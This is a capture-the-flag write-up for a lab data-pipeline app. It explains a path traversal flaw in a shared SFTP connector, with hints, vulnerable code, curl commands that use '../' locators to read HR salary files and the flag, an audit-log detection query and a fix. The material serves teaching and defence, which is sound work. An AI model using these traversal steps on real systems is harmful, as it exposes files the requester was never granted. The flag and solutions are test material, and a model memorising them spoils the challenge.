# 3 Behind the basePath

<!-- flag: FLAG_03 -->

## Stuck?

These are the challenge's hints from CTFd, smallest first. Open one, try again, and only then open the next: everything after this section gives the solution away.

??? tip "Hint 1 (10 points in CTFd)"
    Marketing may preview the shared connection `hr-sftp` with a file name of its choice, the locator, through `POST /api/v1/workspaces/marketing/connections/<id>/preview`. Read how the SFTP connector turns that locator into a path.

??? tip "Hint 2 (25 points in CTFd)"
    The SFTP connector's `remote_path` (`services/engine/engine/connectors/sftp.py`) glues the base path `/upload` and the locator together as text and never refuses `..`. The Delta connector's `resolve` shows the check that is missing.

??? tip "Hint 3 (50 points in CTFd)"
    Preview the locator `../` to list the folder above `/upload`, then `../private/`. The flag is in the last row of `../private/salaries_2025.csv`.

<dl class="finding">
<dt>Finding</dt><dd>F10</dd>
<dt>Severity</dt><dd><span class="sev sev-high">High</span>A shared connection exposes the whole account behind it</dd>
<dt>Weakness</dt><dd><a href="https://cwe.mitre.org/data/definitions/22.html">CWE-22</a> Improper Limitation of a Pathname to a Restricted Directory (Path Traversal)</dd>
<dt>OWASP API</dt><dd><a href="https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/">API1:2023</a> Broken Object Level Authorization</dd>
<dt>Challenge</dt><dd>3, Connectors, 100 points</dd>
</dl>

## Summary

HR shares its SFTP connection with Marketing so Marketing can read the weekly report in `/upload`.
The connector glues the connection's base path and the requested file together without rejecting
`..`, so Marketing can read anything the HR account can read on the server, including the salary
files.

## Where to look

The SFTP connector builds the remote path by string concatenation:

<!-- source: services/engine/engine/connectors/sftp.py:14-22 hl=17 -->
```python title="services/engine/engine/connectors/sftp.py" linenums="14" hl_lines="4"
def remote_path(base_path: str, locator: str) -> str:
    # Locators are relative to the connection's base path; a leading slash is
    # tolerated so "/report.csv" and "report.csv" mean the same file.
    return base_path.rstrip("/") + "/" + locator.lstrip("/")


def read(config: dict, secret: str | None, locator: str, limit: int = 0) -> Table:
    host, port = config.get("host", ""), int(config.get("port", 22))
    path = remote_path(config.get("basePath", "/"), locator)
```

The Delta connector, a few files away, does it properly: it resolves the path and checks that it
stays under the root.

<!-- source: services/engine/engine/connectors/delta.py:9-14 hl=11,12,13 -->
```python title="services/engine/engine/connectors/delta.py" linenums="9" hl_lines="3 4 5"
def resolve(root: str, locator: str) -> str:
    root = os.path.realpath(root)
    path = os.path.realpath(os.path.join(root, locator.lstrip("/")))
    if os.path.commonpath([root, path]) != root:
        raise ConnectorError(f"locator {locator!r} escapes the table root")
    return path
```

## Normal behaviour

### Sign in as Mila

Take Mila's password from her notes ([Welcome](00-welcome.md)) and trade it for a session token.
The next commands send that token along:

```bash
PIPELYN=http://pipelyn.localhost:8080
MILA_PASSWORD=$(sed -n 's/^- Password: //p' player/generated/notes-mila.md)
MILA=$(curl -s "$PIPELYN/api/v1/auth/login" -H 'Content-Type: application/json' \
  -d "{\"email\": \"mila@hoppa.ctf\", \"password\": \"$MILA_PASSWORD\"}" | jq -r .token)
echo "token: ${MILA:0:16}..."
```

```text
token: eyJhbGciOiJIUzI1...
```

If it says `null`, the password did not arrive: run the commands in the lab's folder.

### List the connections Marketing sees

Marketing sees the HR connection because HR shared it:

```bash
P=$PIPELYN/api/v1/workspaces/marketing/connections
curl -s "$P" -H "Authorization: Bearer $MILA" | jq -r '.[] | "\(.name)  \(.type)  \(.config.basePath // .config.root // "")"'
```

```text
crm-prod  rest
crm-sandbox  rest
hr-sftp  sftp  /upload
lake  delta  /lake/marketing
```

### Preview the file the share is for

A preview asks for a file with a locator. This one is the weekly report, which HR meant to share:

```bash
SFTP=$(curl -s "$P" -H "Authorization: Bearer $MILA" | jq -r '.[] | select(.name == "hr-sftp") | .id')
preview() {
  curl -s "$P/$SFTP/preview" -H "Authorization: Bearer $MILA" -H 'Content-Type: application/json' \
    -d "{\"locator\": \"$1\"}"
}
preview weekly-report.csv | jq -c '{path, columns, rows}'
```

```text
{"path":"/upload/weekly-report.csv","columns":["week","timesheets_received","hours_total","overtime_hours"],"rows":[["2026-W50","41","1612","37"]]}
```

### Try an absolute path

An absolute path stays under the base path, which looks safe:

```bash
preview /etc/passwd | jq -c .
```

```text
{"detail":"no such file or directory: /upload/etc/passwd"}
```

### Try `..` on the lake connection

Another connector, the lake, refuses to leave its root:

```bash
LAKE=$(curl -s "$P" -H "Authorization: Bearer $MILA" | jq -r '.[] | select(.name == "lake") | .id')
curl -s "$P/$LAKE/preview" -H "Authorization: Bearer $MILA" -H 'Content-Type: application/json' \
  -d '{"locator": "../finance/close/2026-11"}' | jq -c .
```

```text
{"detail":"locator '../finance/close/2026-11' escapes the table root"}
```

## Exploit

### Go one directory up

The SFTP connector has no such check. Ask for the directory above `/upload`:

```bash
preview ../ | jq -r '.rows[] | join("  ")'
```

```text
private  directory  4096  2026-12-18T10:15:11Z
upload  directory  4096  2026-12-18T10:15:11Z
```

The listing shows HR's whole server folder, with a `private` directory next to `upload`.

### Open the private folder

List it the same way:

```bash
preview ../private/ | jq -r '.rows[] | join("  ")'
```

```text
salaries_2025.csv  file  671  2026-12-18T10:15:11Z
salaries_2026.csv  file  6881  2026-12-18T10:15:11Z
```

### Read last year's salary file

The last row of `salaries_2025.csv` is the payroll sign-off:

```bash
preview ../private/salaries_2025.csv | jq -r '.rows[-1] | join(", ")'
```

```text
E000, Payroll sign-off 2025, HR, , , Approved by J. Kuipers ref PIPE{behind_the_basepath_…}
```

`salaries_2026.csv` is there too, but it is longer than a preview, which is capped at 20 rows.
Getting all of it is the final challenge, [Payday](payday.md).

Every preview is in Marketing's audit log as `connection.previewed`, so a defender reviewing the
log could have spotted the `../` locators.

## Why it works

The connector treats the locator as a file name, but it is a path. `"/upload" + "/" + "../private"`
is `/upload/../private`, which the SFTP server resolves to `/private`. Stripping the leading slash
handles absolute paths and nothing else. The share's boundary exists only in the connector; the
HR account on the SFTP server can read everything under its home.

## Detect it

Every preview is in Marketing's audit log, with the locator as it was sent:

```bash
curl -s "$PIPELYN/api/v1/workspaces/marketing/audit" -H "Authorization: Bearer $MILA" \
  | jq -c '[.[] | select(.action == "connection.previewed" and (.detail.locator | contains("..")))][:3][]
           | {at, actor, locator: .detail.locator}'
```

```text
{"at":"2026-12-21T12:46:06Z","actor":"mila@hoppa.ctf","locator":"../private/salaries_2025.csv"}
{"at":"2026-12-21T12:46:06Z","actor":"mila@hoppa.ctf","locator":"../private/"}
{"at":"2026-12-21T12:46:06Z","actor":"mila@hoppa.ctf","locator":"../"}
```

<!-- detect: "locator":"../private/salaries_2025.csv" -->

The rule: a locator with `..` in it is never legitimate. The engine could also report the path it
resolved, so the log shows `/private/salaries_2025.csv` instead of something that looks relative.

## Fix

Normalise the joined path and refuse anything outside the base path, as the Delta connector does:

```diff
--- a/services/engine/engine/connectors/sftp.py
+++ b/services/engine/engine/connectors/sftp.py
@@
+import posixpath
 import socket
@@
 def remote_path(base_path: str, locator: str) -> str:
-    # Locators are relative to the connection's base path; a leading slash is
-    # tolerated so "/report.csv" and "report.csv" mean the same file.
-    return base_path.rstrip("/") + "/" + locator.lstrip("/")
+    base = posixpath.normpath("/" + base_path)
+    path = posixpath.normpath(posixpath.join(base, locator.lstrip("/")))
+    if path != base and not path.startswith(base.rstrip("/") + "/"):
+        raise ConnectorError(f"locator {locator!r} escapes the base path {base}")
+    return path
```

The client cannot see symlinks on the server, so the stronger fix is on the server: give each share
its own account, chrooted to the shared folder.

## In real life

- Pentest finding **F10**.
- [CWE-22](https://cwe.mitre.org/data/definitions/22.html) Improper Limitation of a Pathname to a Restricted Directory (Path Traversal): `..` in the locator leaves the base path.
- OWASP API Security Top 10 2023: [API1:2023 Broken Object Level Authorization](https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/), files outside the share are objects Marketing was never given.

### Further reading

- [OWASP: Path Traversal](https://owasp.org/www-community/attacks/Path_Traversal)
